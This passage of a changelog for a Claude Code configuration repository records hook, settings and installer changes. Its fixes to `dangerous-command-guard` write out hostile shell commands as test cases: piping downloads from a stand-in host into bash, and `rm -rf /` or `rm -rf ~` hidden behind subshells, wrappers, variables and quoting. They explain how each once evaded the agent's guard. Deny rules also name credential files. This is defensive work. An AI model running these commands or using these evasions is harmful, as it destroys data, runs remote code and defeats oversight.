- `permissions.deny` in both profiles names eight built-in tools (`DesignSync`, `SendToProject`, `SendToProjectContext`, `RemoteTrigger`, `ArtifactData`, `ArtifactComments`, `SendFeedback`, `PushNotification`) and the claude.ai Claude Docs and Google Drive connector servers. A bare tool name in `permissions.deny` removes the tool's definition from every request, and none of these was called in 30 days on the measuring machine. In print-mode sessions on Claude Code 2.1.318 this took 8 definitions out of the main request and out of a general-purpose subagent's request, and the first request went from 50,138 to 41,651 tokens. The tools stop working on every install after a reinstall, and no machine-local setting can lift the rule; to use one again, remove it from both profiles. `docs/TOKEN_OPTIMIZATION.md` lists what each tool did. (#1000)
- On POSIX, `merge-gate-guard` starts only when a Bash call contains `gh pr merge`, and `memory-access-logger` only on reads under a memory directory, through an `if` rule on each handler. Both started on every call before, so a Bash call now starts one hook process instead of two. `dangerous-command-guard` and `memory-write-guard` still start on every call. `global/settings.windows.json` is unchanged: its Bash dispatcher already routes `merge-gate-guard` only when the command contains `gh`, and the path rule has not been tested on Windows. (#996)
- `project/CLAUDE.md` no longer lists path-triggered rules, and the PowerShell guidance in `core/environment.md` moved to `reference/workflow/command-construction.md`, which saves about 1,085 est. tokens in every session. A Windows session may see more permission prompts until it loads the reference. (#994)
- The skill files that fan work out to other agents now tell the calling session not to have several agents each read the same large document in full: `harness/reference/agent-design-patterns.md`, Templates A and B of `harness/reference/orchestrator-template.md`, `fleet-orchestrator/reference/worker-template.md`, and `reference/team-mode.md` of doc-review, implement-all-levels, issue-work, pr-work and release, all under `global/skills/_internal/`. The caller splits the work by document first. When one document has to go to several agents, it builds a heading-to-line index once, gives each agent a path and line range, and tells it to read only that range and to use Grep for the rest. In a 30-day measurement, sibling subagents reading files another sibling had already read made up about half of subagent Read-result residency (#998). The rule is not in an always-loaded `CLAUDE.md`, so it adds nothing to every request. (#1002)
- Reading a code file now injects one rule, `project/.claude/rules/coding/essentials.md` (5,106 bytes), instead of six: `coding/standards.md`, `coding/implementation-standards.md`, `coding/error-handling.md`, `coding/performance.md`, `coding/safety.md` and `security.md` (22,324 bytes together). The new rule keeps their rules and checklists, and its `paths` are the union of theirs, so each topic now also loads for file types that only another of the six covered. The six full texts moved to `project/.claude/reference/coding/` and `project/.claude/reference/security.md`, with one relative link in `error-handling.md` updated; the new rule ends with a pointer to them, and `project/CLAUDE.md` is unchanged. The skill reference mirrors are still built from the full texts. In 30 days on the measuring machine, each of the six was injected between 173 and 192 times (#998). Reinstalling with `install.sh` or `install.ps1` removes the old rule files from a project unless they were edited locally; a project set up with `init-project` keeps them until they are deleted by hand, and its minimal profile now copies the `rules/coding/` folder (`essentials.md` and `cpp-specifics.md`) instead of `security.md`. (#1003)
- `docs/install.md`, "Machine-local settings keys", names `disableClaudeAiConnectors` as a key to set per machine, and `docs/TOKEN_OPTIMIZATION.md` points to it. The #1000 deny entries remove the claude.ai connector tools but not the connector server instructions, which still reach every session: in a print-mode session on 2.1.319 the Claude Docs instructions arrived as an `mcp_instructions_delta` record, and with the key set that record was gone. The profiles still do not set the key, because it turns off every claude.ai connector, including ones a machine uses; a machine that uses none sets it in `~/.claude/settings.json`, and the installer carries it forward like any key the profile does not define. Decided by the maintainer as option B on 2026-11-08. (#1014)
- Four path-triggered rules that are mostly general guidance now inject a short rule instead of their full text: `project-management/documentation.md` (1,971 to 517 bytes), `project-management/testing.md` (2,765 to 714), `workflow/ci-resilience.md` (5,329 to 1,161) and `operations/ops.md` (3,714 to 755). Each short rule keeps the frontmatter, so it loads on the same paths, and keeps only the lines a session cannot work out for itself: the 80% coverage gate, the `// DEVIATION:` comment convention, the CI merge, failure and toolchain rules, and the comment convention for workarounds. It ends with a pointer to the full text, which moved unchanged to `project/.claude/reference/project-management/`, `reference/workflow/` and the new `reference/operations/`. As in #1003, the skill reference mirrors are built from the full texts, and `project/CLAUDE.md` is unchanged. `rules/api/observability.md` and its three mirrors link to the full `ops.md`. In the 24 days the issue measured, these four were injected 183 times, 505,972 characters. A reinstall replaces the four rule files in place unless they were edited locally; a project set up with `init-project` keeps the full texts as rules until they are updated by hand. Decided by the maintainer as option A on 2026-11-08. (#1013)
- `global/CLAUDE.md`, which every request in every session loads, is 2,876 bytes instead of 4,908. The Skill Aliases table, whose 19 rows all paired a keyword with `~/.claude/skills/_internal/<keyword>/SKILL.md`, is now that path pattern and one keyword bullet; the three Routing bullets that repeated table entries (Lifecycle skills, Sonar fix, the pointer to the section), the Read-before-Edit invariant, which the Edit and Write tools enforce on their own, the `## Updating` section and the heading's history note are gone. Every keyword and the other six invariants are unchanged. `/doctor` flagged the file at about 1k tokens per request; the cut is about 510 est. tokens. #437 kept the Read-before-Edit line on purpose; this reverses that. The `sonar-fix` skill no longer says its alias registration is deferred, and the installer comments, the `install.ps1` summary line, `QUICKSTART.md` and both `docs/guides/FEATURES` guides call the aliases a list. (#1019)
- The installers register `memory-write-guard`, `memory-integrity-check` and `memory-access-logger` only where memory sync is set up: `~/.claude/memory-shared` exists, or `CLAUDE_MEMORY_REPO_URL` is set for the install run, because `install_memory_sync` clones after `settings.json` is staged. Elsewhere `scripts/install.sh`, `bootstrap.sh`, `scripts/install.ps1` and `bootstrap.ps1` drop the three handlers from the staged profile, with any matcher entry or event they leave empty, and say which ones. On Windows this takes the `Edit|Write` dispatcher too, whose only guard is `memory-write-guard`; a test fails if it gains another. Each hook exited early without memory sync, but its process still started: `memory-write-guard` on every Edit and Write (28 ms per call idle on macOS, a median of 429 ms under load in the #897 measurement), `pwsh` for the dispatcher on Windows, and `memory-access-logger` on every read of the auto-memory, which its `if` rule also matches. An `if` on the write guard would not do: it holds one rule, and a path rule matches the requested path only (#997), so a symlink could skip the guard. `scripts/verify.sh` and `scripts/verify.ps1` compare the deployed `hooks` with the profile as the machine receives it, built by the same helper, so a machine without memory sync verifies clean and one that still registers the memory hooks shows a `hooks` difference until it is reinstalled. The hook files and validators still ship; after setting up `~/.claude/memory-shared` by hand, re-run the installer to register the hooks. (#1024)

### Removed

- The `WorktreeCreate`, `WorktreeRemove` and `PermissionDenied` hooks and the `cleanup` hook on `SessionEnd`, from both profiles, with their `.sh` and `.ps1` scripts and tests. `global/hooks/lib/rotate.sh` and the `Invoke-LogRotation` and `Get-FileSizeBytes` helpers of `CommonHelpers.psm1` go too: only `permission-denial-logger` used them. A `WorktreeCreate` hook replaces Claude Code's own `git worktree` logic, also inside a git repository. On Claude Code 2.1.325, `claude -p -w <name>` in this repository and a subagent with `isolation: "worktree"` both started in an empty directory under `~/.claude/worktrees/` that was not a git repository, `WorktreeRemove` left both behind, and `worktree.baseRef` had no effect. Now a git repository gets a real worktree, and outside git `--worktree` fails instead of starting without the project files. `PermissionDenied` fires only in auto mode, which both profiles disable: a session with two rejected tool calls left no `permission-denials.jsonl`. `cleanup` deleted `claude_*` and `tmp.*` entries from `TMPDIR`, but nothing creates `claude_*`, the measuring machine had no matching entry, and `tmp.*` can belong to another program. `global/settings.json` registers 6 hooks instead of 10, and a reinstall prunes the installed copies unless they were edited locally. `docs/MEMORY_SYNC.md` and `docs/THREAT_MODEL.md` no longer say that `cleanup.sh` rotates `/tmp/claude-memory-sync.{out,err}`, which it never did, and `docs/design/permission-event-hooks.md` marks its wrong premise. (#1023)

### Fixed

- `dangerous-command-guard` inspects a one-word subshell such as `(bash)`, which it dropped as the pattern of a case arm: `curl http://x | (bash)`, `curl http://x | ($SHELL)` and `echo 'rm -rf /' | (bash)` were allowed on both ports and are denied. Only a closing `)` and redirections may follow a subshell, while a case pattern is followed by its command, so `(bash) 2>&1`, `( (bash) )` and `(bash) <<< '...'` are read as bash and `case $x in (a) ls;; esac` stays allowed. A `cd` in a one-word subshell ends with it. Over 16 KiB, the fetch regex and the pipe test that keeps quoted spans accept a `(` or a `{` before the shell, so `curl http://x | { bash; }` is denied there as on the tokenized path. (#1034)
- `dangerous-command-guard` no longer reads the `&` or `|` of a redirection as a command separator. `curl http://x 2>&1 | bash` reached the guard as `curl http://x 2>`, `1` and `bash`, so the fetch rule and the standard input rule saw no pipe and allowed it; it is denied, as `curl http://x 2>/dev/null | bash` was. `2>&1`, `>&2`, `<&0`, `&>file`, `&>>file` and `>|file` stay words of their command; a lone `&`, `&&` and `|&` still split. A redirection in front of the command whose target is the next word is dropped with its target, so `>& f rm -rf ~` and `<< EOF rm -rf ~`, allowed before, are denied, and `&>/dev/null rm -rf ~` stays denied. A redirection no longer keeps the text of `echo` or `printf` from a shell: with a pipe, zsh (MULTIOS, on by default) writes standard output to the pipe as well as to the file and reads the pipe before a file or a here-string, so `echo 'rm -rf /' > f | bash`, `echo 'rm -rf /' >&2 | bash` and `echo 'rm -rf /' | bash < f` are denied, and every here-string of the shell is inspected. On POSIX the splitter now honours a backslash outside quotes, as the PowerShell port did: `echo \' ; rm -rf ~` and `echo \" ; rm -rf ~` were allowed, because the escaped quote opened a string that hid the `;`, and are denied; `echo \; rm -rf ~` is one command and allowed. (#1033)
- `dangerous-command-guard` inspects the text a shell reads as commands on standard input, which it allowed before: a here-string (`bash <<< 'rm -rf /'`) and what an `echo` or `printf` writes into the pipe (`echo 'rm -rf /' | bash`, also behind a wrapper or as `$SHELL`). The text gets the decision of the same command run with `bash -c`, within the same nesting bound. The shell must read its commands from standard input: no `-c`, and no script operand unless `-s` is given. Single quotes keep an expansion for the shell to run, so `echo '$X' | bash` is denied like `bash -c '$X'`; an expansion the producer makes (`echo "$CMD" | bash`), a printf conversion other than `%s`, and an escape that is not computed ask. A substitution that fetches (`echo "$(curl ...)" | bash`) is remote execution. An `echo` with a backslash is read with and without its escapes, as bash and zsh differ there. Over 16 KiB, a line that pipes into a shell keeps its quoted spans, so `echo 'rm -rf /' | bash` is denied there too. The splitter makes `<<<` a word of its own, so `bash<<<'...'` reads as `bash <<< '...'`. (#1029)
- Two PowerShell suites no longer write to the real logs under `~/.claude/logs` of whoever runs them. `tests/hooks/test-bash-guard-dispatcher.ps1` sets `CLAUDE_LOG_DIR` to a scratch directory; it had added 8 lines to `dangerous-command-guard.log`, among them 4 denials of `rm -rf /`, and 13 to `shell-env-secret-guard.log` on every run. `tests/hooks/test-prune-permission-rules.ps1` runs the hook with `HOME` and `USERPROFILE` on a scratch home, as its bash twin does; it had added 12 lines to `permission-prune.log`. `prune-permission-rules.ps1` now finds its home in `HOME`, then `USERPROFILE`, as `memory-access-logger.ps1` does, so that the redirect also holds on Windows, where the automatic `$HOME` need not follow either. Both suites check that the lines land in the scratch location. (#1030)
- `dangerous-command-guard` no longer denies a recursive `rm` of every absolute path as a delete "at root directory". It denies `/`, a top-level directory (on macOS also `/private/<dir>`), a home directory, a parent of `$HOME`, `~` and `$HOME`, by spelling or through `..` or a symbolic link, and on `.ps1` also a drive root, `C:\<dir>`, `C:\Users\<name>` and a network share or its top-level directory. A path below a session temp root (`/tmp/claude-<uid>`, `$TMPDIR`, the macOS per-user temp directory) is allowed when the path it resolves to stays below the root, so cleaning a scratchpad works. Any other absolute path asks, and so do `~/x` and `$HOME/x`, which were denied: a path gets the decision of its absolute form, however it is spelled. The deny reason names what matched. Over 16 KiB the regex scan denies the same tier and asks on any other recursive `rm`. The golden fixture `deny/19` removes `/var` instead of `/var/log`, which now asks. (#1027)
- `dangerous-command-guard` has a 30 s timeout on POSIX instead of 5 s, the budget of `memory-write-guard`, `merge-gate-guard` and both Windows dispatchers. A PreToolUse timeout is fail-open, and on the measuring machine one run was cancelled at 5,018 ms, so its Bash call ran without the guard. (#1023)

- `dangerous-command-guard` inspects shells called through a variable and tightens the scan of over-budget input. `$SHELL -c 'rm -rf /'` and `"$BASH" -c 'rm -rf ~'` deny like `bash -c`. `${X:-word}` resolves to its literal default. Any other unresolved head, and a `$(...)` or backtick head at any depth, asks when the arguments would be refused for `rm` or for a shell. `declare`, `local`, `readonly` and `typeset` count as assignments; `unset` and array values forget the name. Over 16 KiB, the regexes read the text with continuations joined and quoted prose blanked, accept the `rm` target before the flags, ask on a `git push` with no refspec and skip dry-run pushes. On `.ps1`, every coarse regex uses `RegexOptions.NonBacktracking` where the runtime has it and keeps the 1 s timeout. (#981)
- `permissions.deny` denies more credential files in the home directory, which the `**/` rules never reach from a project directory: `~/.netrc`, `~/.pypirc`, `~/.docker/config.json`, `~/.kube/config`, `~/.gnupg/`, `~/.config/gh/hosts.yml`, `~/.aws/sso/cache/` and `~/.aws/cli/cache/`. Each rule also becomes a sandbox read-deny, so a sandboxed tool loses the file too; `ENFORCEMENT.md` gives the decision and the cost per file. `~/.npmrc` stays readable on purpose, because a deny makes npm silently use the public registry. On Windows, `bash-sensitive-read-guard.ps1` also matches `gh`'s `hosts.yml` and the AWS caches, and its header no longer claims that the sandbox covers every read outside the working directory. (#982)
- `bootstrap.sh` and `bootstrap.ps1` deploy `commit-settings.md` rendered for the resolved language policy, as `install.sh` and `install.ps1` do. They copied the raw English file, so an install under any other policy gave Claude the wrong artifact-language rule, and `verify` reported one DIFF. A reinstall repairs an existing install: an unedited raw copy is replaced without a prompt, and a locally edited one prompts once. (#984)
- The memory hooks compare paths in one form on every platform. `memory-write-guard.ps1` no longer lets a write that names the real target of a symlinked `HOME`, or that reaches a real `HOME` through a link, miss the prefix gate and go unvalidated. `memory-access-logger.ps1` logs one key for every spelling of a file; a new file used to reach `Split-Path -LiteralPath`, which throws on PowerShell 7. `memory-access-logger.sh` resolved the path but not the memory root, so under a symlinked `HOME` every read left no line in the audit log. `Resolve-HookPath` now follows a link in any path component, and both `.ps1` hooks use it. (#983)
- `dangerous-command-guard` reads the real command of a sub-command, not its first word. Shell grammar no longer hides one: `for x in a; do rm -rf ~; done`, `if true; then git push origin main; fi`, `(rm -rf ~)` and `{ rm -rf ~; }` get the decision of the bare command. Wrappers are stripped with their own flags, in any number and order: `sudo -n rm -rf ~`, `command rm -rf ~`, `timeout 5 rm -rf ~`, `env -i rm -rf ~`, `A=1 B=2 rm -rf ~`, and `curl ... | sudo bash`, which were all allowed. Words go through real quote removal, so `r"m" -rf ~` and `git push origin HEAD:'main'` are denied, and `>(...)` is split like `<(...)`. `rm` through `xargs` or `parallel` asks, as through `find -exec`, and `find -exec` inspects its whole command. `while IFS= read -r line` and `IFS= read` are no longer refused. (#991)
- The CI wait guidance agrees with the `gh` invariant in `global/CLAUDE.md`. The issue-work, pr-work and release skills, the issue-work and pr-work team-mode references, and the `workflow/ci-resilience.md` and `workflow/build-verification.md` rules told the agent not to use `gh run watch`, to `sleep` in the foreground and to poll every 30 seconds, and `pr-work/reference/build-verification.md` took the run ID with `RUN_ID=$(gh run list ...)`, which runs `gh` inside the sandbox. They now wait with one `gh pr checks <n> --repo <owner/repo> --watch --interval 30 --fail-fast` call, in the background or in the foreground with a 10-minute timeout, and read the result with one plain `gh pr checks` call. The merge gate, the 10-minute limit with its resume hand-off and the three-attempt limit are unchanged. `ci-resilience.md` and `pr-work/SKILL.md` no longer point to the removed "Environment Workarounds" section, and name `docs/SANDBOX_TLS.md` and `scripts/verify-tls.sh` as files of this repository. `tests/scripts/test-ci-wait-guidance.sh`, run by `validate-skills.yml`, fails when an installed file forbids the watch commands again. (#1011)
- The two installed `CLAUDE.md` files name only paths that exist after an install. The "Routing" section of `global/CLAUDE.md`, which loads in every session, gave the skill files by their repository paths (`global/skills/...`) and six documents under `docs/` that no installer copies, so outside this repository every one of those pointers led nowhere. The skills are now named by their installed paths (`~/.claude/skills/...`), and the six documents are kept in one entry marked as files of the claude-config repository; the section is 813 bytes instead of 815. `project/CLAUDE.md` pointed to `.mcp.json.example`, which only `init-project --profile full` copies; it now names the file in the repository and says which command copies it. (#1012)
- `token_audit.py` measures the gap before an automatic compaction from the last response instead of the last message. Since Claude Code 2.1.319 an idle summary can be made in advance and applied when the next prompt arrives; that prompt is logged just before the compaction, so the gap came out as zero and the idle compaction was counted as `threshold`. On the measuring machine this happened to 2 of the 32 automatic compactions between 2026-11-05 and 2026-11-15, at 404,299 and 415,050 tokens, which the #1004 trial would have read as compactions at its 500k window. The 30-day window of the #1004 baseline has no such compaction and gives the same counts as before. (#1004)

## 1.16.0 - 2026-10-30

Tracks: `suite` 1.16.0 and `hooks` 2.0.0 (the hook-set reduction below);
`plugin` 2.3.0, `plugin-lite` 1.1.0 and `settings-schema` 1.17.1 are
unchanged.

**Breaking:** the hook set shrinks from 42 registrations in
`global/settings.json` to 10, and the removed guards no longer block
anything: commit messages, PR and issue text, `gh` writes, merges and pushes
of a policy kind, inline interpreters, and Edit/Write without a prior Read all
pass the Claude Code hook layer now. A reinstall over an existing install
prunes the retired hook files from `~/.claude/hooks/` through the install
manifest and keeps any file you edited locally. The native controls that
replace them are `permissions.deny` (sensitive files; a `Read` deny also
blocks Edit and Write on the path from Claude Code 2.1.228), the native
Edit/Write read-before-edit contract, the Bash sandbox read-deny and write
allowlist on macOS and Linux, the `commit-msg` and `pre-push` git hooks,
`settings.json` `attribution: ""`, and the server-side workflows. Logs that
the removed loggers wrote stay in `~/.claude/logs/`; nothing rotates or
deletes them. (#964)

### Removed

- Bash-channel policy guards: `bash-write-guard`,
  `bash-sensitive-read-guard` and `shell-env-secret-guard` (`.sh` only; the
  `.ps1` guards stay on Windows, which has no OS sandbox),
  `gh-write-verb-guard`, `github-api-preflight`, `commit-message-guard`,
  `attribution-guard`, `pr-language-guard`, `traceability-guard`,
  `conflict-guard`, `pr-target-guard` and `push-target-guard`, with their
  tests. `markdown-anchor-validator` leaves the project layer, the Windows
  Bash dispatcher and `global/hooks/`; `AttributionValidator.psm1`, which
  nothing imported any more, goes too. PreToolUse `Bash` runs 2 hooks instead
  of 14. (#967)
- File-channel policy guards: `pre-edit-read-guard` (its PreToolUse guard and
  its PostToolUse `Read` tracker) and `sensitive-file-guard`, with their tests
  and the hook-ordering test that pinned their order. (#968)
- Loggers, context injectors and the team limit: `session-logger`,
  `version-check`, `post-compact-restore`, `prompt-validator`,
  `post-task-checkpoint`, `tool-failure-logger`, `subagent-logger`,
  `pre-compact-snapshot`, `instructions-loaded-reinforcer`,
  `task-created-validator`, `task-completed-logger`, `config-change-logger`,
  `cwd-change-logger` and `team-limit-guard`, with their tests, plus
  `global/hooks/known-issues.json` and `env.MAX_TEAMS` in both settings
  files. `post-task-checkpoint` no longer auto-commits after `Task`/`Agent`
  calls, and team creation is no longer capped. (#969)
- Code left without a consumer after #964: the hook libraries
  `LanguageValidator.psm1`, `path-utils.sh` and `rotate.ps1` (with the
  `LanguageValidator.psm1` test), `global/scripts/team-report.sh` and
  `team-report.ps1`, whose log sources the removed loggers wrote, the unused
  `CommonHelpers.psm1` import in `cleanup.ps1`, and
  `New-HookWarningResponse`. The installers, `bootstrap.*` and `verify.*` no
  longer require or check the removed libraries, and a reinstall prunes the
  installed copies. `HOOKS.md` lists each deployed library with its
  consumer. (#975)

### Changed

- `dangerous-command-guard` keeps its file name (installed plugins read it as
  a probe key) and gains an `ask` tier. It still denies recursive `rm` of
  `/`, absolute paths, `~` and `$HOME`, a download piped to an interpreter,
  `chmod 777`/setuid and IFS obfuscation, and now also denies a direct push
  to `main`/`master`/`develop`, `gh repo delete` and `gh api -X DELETE` on
  `repos/<owner>/<repo>`. It asks before `git reset --hard` and discarding
  `checkout`/`restore` on a dirty work tree, `git clean -f`,
  `git stash drop|clear`, `git push --force`/`+<ref>`/`--delete`/`:<ref>`,
  recursive `rm` of `.`, `..`, `*`, `.*`, `.git` or a path outside the
  repository, `find -delete`/`-exec rm`, `gh <group> delete` and other
  `gh api -X DELETE` calls. The payloads of `bash|sh|... -c` and `eval` are
  scanned with the same rules (three levels deep, fail-closed when they
  cannot be inspected) instead of being denied outright, `source`/`.` of a
  file is allowed, and only `deny` and `ask` decisions are logged. On Windows
  `bash-guard-dispatcher.ps1` merges `deny` > `ask` > `allow` instead of
  turning `ask` into `deny`. (#966)
- `merge-gate-guard` keeps only the checks-not-green deny; the squash-only
  merge-method arm is gone and repository settings decide the merge method.
  (#967)
- `permissions.deny` in both settings files gains 17 `Read(...)` rules that
  carry every pattern `sensitive-file-guard` denied. A `Read` deny also
  blocks Edit and Write on the same path, which needs Claude Code 2.1.228 or
  later. `memory-write-guard` is the only file-channel hook and registers on
  `Edit|Write`; the Windows `edit-guard-dispatcher.ps1` routes it alone and
  fails open on unparseable input. The full-suite probe now follows the
  settings deployment, so the plugin's inline sensitive-file guard stays
  dormant for full-suite installs. (#968)
- `cleanup` no longer rotates the logs of the removed loggers. (#969)
- `HOOKS.md` opens with a hook policy section (the deny / ask / allow rule,
  the kept set, and where each removed rule lives now), and
  `ENFORCEMENT.md`, `COMPATIBILITY.md`, `PREREQUISITES.md`, the READMEs,
  `global/commit-settings.md`, the `global/CLAUDE.md` read-before-edit line
  and the skills that cited a removed hook describe the minimal set. Past
  changelog entries, `global/VERSION_HISTORY.md`, the dated audit reports
  under `docs/` and `.github/.issue-drafts/` keep the old names as history.
  (#964)

### Fixed

- `dangerous-command-guard` closes three bypasses. `git switch -f`,
  `--force` and `--discard-changes` ask on a dirty work tree, as
  `git checkout -f` does. Outside a `bash -c`/`eval` payload, a `$X` or
  `${X}` command head is resolved from an earlier `X=value` or
  `export X=value` of the same command (`X=rm; $X -rf ~` is denied); an
  unresolved one asks when its arguments would make `rm` deny or ask. Input
  over the 16384-byte tokenizer budget now also denies recursive `rm` of `~`
  or `$HOME`, a push to `main`/`master`/`develop`, `gh repo delete` and
  `gh api -X DELETE repos/<owner>/<repo>`, and asks when it contains a
  keyword of any ask arm, instead of allowing everything but three patterns.
  The `.ps1` twin matches. (#971)
- `scripts/memory/secret-check.env.example` is renamed to
  `secret-check-env.example`, which no `permissions.deny` pattern matches,
  so sandboxed `git status` in a clone no longer prints
  `Operation not permitted` for it. `permissions.deny` adds
  `Read(~/.aws/credentials)`, because `**/` rules and the sandbox read-deny
  built from them are relative to the working directory. `~/.ssh` stays
  readable on purpose: sandboxed SSH commit signing reads the key file. The
  docs no longer claim the sandbox covers secret files outside the working
  directory; `ENFORCEMENT.md` records the `~/.ssh` gap. (#973)
- `memory-write-guard.ps1` no longer fails open on PowerShell 7. It called
  `Split-Path -LiteralPath` with `-Leaf` and `-Parent`, a parameter
  combination PowerShell 7 rejects, so every path under the memory root
  threw and `edit-guard-dispatcher.ps1` turned the crash into an allow. The
  guard now uses `[System.IO.Path]`, which also resolves a new file through
  its existing parent again. `tests/hooks/test-memory-write-guard.ps1`
  mirrors the `.sh` suite. (#972)
- A reinstall over an existing install no longer asks the wrong questions or
  keeps retired state. A file that already equals the source now refreshes
  its stored manifest hash, so a file aligned by hand upgrades silently on the
  next upstream change instead of reporting a local edit. `install.sh` guards
  `commit-settings.md` once, as the rendered `.tmpl`, instead of copying the
  raw file first, so a local edit gets one prompt instead of two. All four
  installers seed `hooks/known-issues.json`, which reached installs outside
  the manifest, so an unedited copy is pruned and an edited one is kept with
  a notice. The settings merge drops the retired `env.MAX_TEAMS` and prints
  `removed retired setting: env.MAX_TEAMS`; other unknown keys are still
  carried. `verify.sh` and `verify.ps1` compare the installed
  `commit-settings.md` with `commit-settings.md.tmpl` rendered for the
  `CLAUDE_CONTENT_LANGUAGE` of the installed `settings.json`, so a
  non-english install no longer reports a permanent DIFF. (#974)
- Memory sync, from a first setup on a new primary machine:
  - `validate.sh`, `backfill-frontmatter.sh` and `semantic-review.sh` read
    `type` from the `metadata:` map that Claude Code's auto-memory writer
    produces, when there is no top-level `type`. A top-level value still
    wins; the spec moves to v1.1.0. (#956)
  - `install.sh` warns when the memory repository has no
    `scripts/install-hooks.sh`, instead of silently leaving the data-side
    pre-commit gate missing. (#959)
  - `install.sh` and `bootstrap.sh` deploy
    `scripts/memory-{sync,status,notify}.sh` and `scripts/memory/*.sh` to
    `~/.claude/scripts/`, manifest-tracked.
    Before, the launchd/systemd units ran a missing script, and
    `memory-write-guard.sh` skipped validation because its validators were
    not found. `verify.sh` compares them on non-Windows trees. (#958)
  - `secret-check.sh` no longer ships the maintainer's account and handle as
    defaults. `OWNER_HOME_USER` defaults to the account running the check, and
    `OWNER_GITHUB_HANDLE` has no default: set it to keep accepting your
    `users.noreply.github.com` address. (#957)

## 1.15.0 - 2026-10-23

### Added

- `scripts/readme_lint.py`, a standard-library README lint ported from
  kcenon/dcmtk-docker (itself from kcenon/common_system `c2f4037`). It checks
  `README.md` and `README.ko.md`: at most 300 lines, a `Status:` line and a
  release link that matches the `suite` field of `VERSION_MAP.yml` within the
  first 20 lines, badges only for workflows in this repository, no
  promotional qualifiers, and no unsourced measurements. Its 23 behavior tests
  are in `tests/scripts/test_readme_lint.py`; `.github/workflows/doc-audit.yml`
  runs both on pull requests, and `docs/contributing/README_POLICY.md` states
  the rules. (#931)

### Changed

- `README.md` and `README.ko.md` are entry pages of 153 lines each, down from
  1,112 and 1,063: status and release, quick start, what you get, a short
  installation section, a documentation index, versioning, contributing and
  license. The other sections moved verbatim to `docs/guides/INSTALLATION.md`,
  `STRUCTURE.md`, `FEATURES.md` and `USE_CASES.md`, each with a Korean copy
  (`*.ko.md`). While moving, the plugin size column (no source), the list of
  three workflows (the directory holds ten), the Agent Teams key bindings
  (defined by Claude Code, now a link to its documentation) and four
  qualifiers were removed or rewritten, and the pages no longer carry the
  "86% reduction" figure; `docs/TOKEN_OPTIMIZATION.md` keeps the measurements.
  (#931)
- The static version and license badges are gone. The `suite` version now
  lives in the status-line release link, which `scripts/sync_versions.sh` /
  `.ps1` update and `scripts/check_versions.sh` / `.ps1` check in label and
  tag; the documented `GITHUB_REF` examples they maintain moved with the
  installation text to `docs/guides/INSTALLATION.md` and its Korean copy.
  (#931)
- `gh` runs outside the sandbox: `global/settings.json` lists `gh *` in
  `sandbox.excludedCommands`, so a single `gh` command no longer fails TLS
  (`OSStatus -26276`) and keyring access inside the sandbox and then prompts
  for an unsandboxed retry; the existing `Bash(gh ...:*)` allow rules approve
  it. `global/CLAUDE.md` adds an always-on invariant to keep one `gh` command
  per Bash call, because the exclusion applies only when the whole call
  matches. `docs/SANDBOX_TLS.md` documents the remediation, the keyring, and
  per-machine `allowRead` entries for source trees that hit a read deny.
  (#952)
- `global/settings.json` adds `~/.npm` to `sandbox.filesystem.allowWrite`, so
  `npm` and `npx` can use their cache inside the sandbox. (#952)

### Fixed

- `sandbox.excludedCommands` entries `docker` and `watchman` in
  `global/settings.json` and `global/settings.windows.json` are now
  `docker *` and `watchman *`. A pattern without a wildcard is an exact match,
  so the bare entries never excluded a command with arguments. (#952)

## 1.14.0 - 2026-09-29

### Added

- `tests/scripts/test-check-installer-pins.sh`, wired into
  `validate-hooks.yml`, runs the checker over `file://` fixtures for every
  exit code, with positive controls that a failing check does not stop the
  checks after it. Its last case runs `--offline` against the repository, so
  a PR that reshapes a pin line or leaves the two bash pins different fails
  before merge. (#936)

### Changed

- Ten path-triggered rules under `project/.claude/rules/` keep their
  principles and hand their worked examples to `project/.claude/reference/`.
  A `paths:` rule is injected whole when one matching file is read, so the
  examples were paid for on every such read: the ten rules shrink from
  107,065 to 26,977 LF bytes (each under 4,000), which takes one read under
  `**/api/**` from 41,500 bytes of injected rules to 7,520. The
  examples move verbatim to `api/{api-design,architecture,observability}-examples.md`,
  `coding/{performance,error-handling,safety}-examples.md`,
  `project-management/{documentation-templates,build-examples,testing-examples}.md`
  and `security-examples.md`; each rule ends with a pointer to its file and
  `project/CLAUDE.md` lists all ten under `## Reference Docs` for
  `@load: reference/<name>`. `api/api-design.md` keeps the
  `Standardized Error Responses` block, now under `## Error Handling`,
  because `api/rest-api.md` cites it as the canonical error format.
  Frontmatter and `paths:` are unchanged. The 29 skill mirrors regenerated
  from these rules by `scripts/sync_references.sh` shrink from 293,020 to
  77,402 bytes, and because skills pull them in with `@./reference/<name>.md`
  a skill invocation gets lighter by the same text. Plugin skills become
  principles-only: the plugin does not ship `project/.claude/reference/`,
  and no example mirrors were added to `reference-map.yml`. (#926)

### Removed

- `global/commands/_policy.md`, a 413-byte stub left over from the
  pre-skills layout. It installed as `~/.claude/commands/_policy.md` and
  registered the slash name `_policy` under the same H1 as
  `global/skills/_policy.md`, so Claude Code kept one of the two and dropped
  the other without a message. Every line of the stub is already stated in
  `global/commit-settings.md`, the `git-commit-format.md` and
  `github-issue-5w1h.md` workflow rules, and the CI gate in
  `global/CLAUDE.md`. All four installers now list `commands/_policy.md` as
  a retired managed file, so an upgrade removes an unmodified deployed copy
  and keeps an edited one. `scripts/install.sh` lists `~/.claude/commands/`
  in its summary only when that directory exists, as `scripts/install.ps1`
  already did. (#927)

- Three lists in `project/CLAUDE.md` that a session can rebuild from what it
  already holds: `## Auto-Loaded Rules` (the six `alwaysApply: true` rules,
  which are injected into the same context with their paths whenever the
  file loads), `## Agents` (the eight file names under
  `project/.claude/agents/`) and the skill-name line under `## Skills` (the
  eleven directory names under `project/.claude/skills/`). The file goes
  from 3,698 to 2,896 LF bytes, and that text was resident in every session
  of every project that installs the template. This reverses the #908
  decision to keep the skill list: the names are one directory listing
  away, and a hand-maintained list drifts where a listing cannot -- one
  deployed copy had both name blocks removed on 2026-08-25 and the
  divergence from the source went unnoticed until 2026-09-05. The
  `skillOverrides` caveat that #908 added stays as the body of `## Skills`,
  reworded to say that a directory listing of `.claude/skills/` does not
  tell which skills are active. `## On-Demand Rules (path-triggered)`,
  `## Reference Docs` and `## MCP` are unchanged. (#928)

### Fixed

- `README.md` and `README.ko.md` now match the repository in five places.
  Both plugin install commands name the marketplace `kcenon-plugins` from
  `.claude-plugin/marketplace.json`: the lite plugin pointed at
  `kcenon/claude-config-lite`, a repository that does not exist, and the
  full plugin used `@kcenon/claude-config` as the marketplace name. The
  `project/.claude/` tree lists all eleven skills, including `doc-update`,
  once; the English copy listed `skills/` twice and the Korean copy showed a
  `commands/` directory that the template no longer has. The team-member
  clone uses the placeholder `YOUR_PROJECT_REPO_URL` instead of a link to
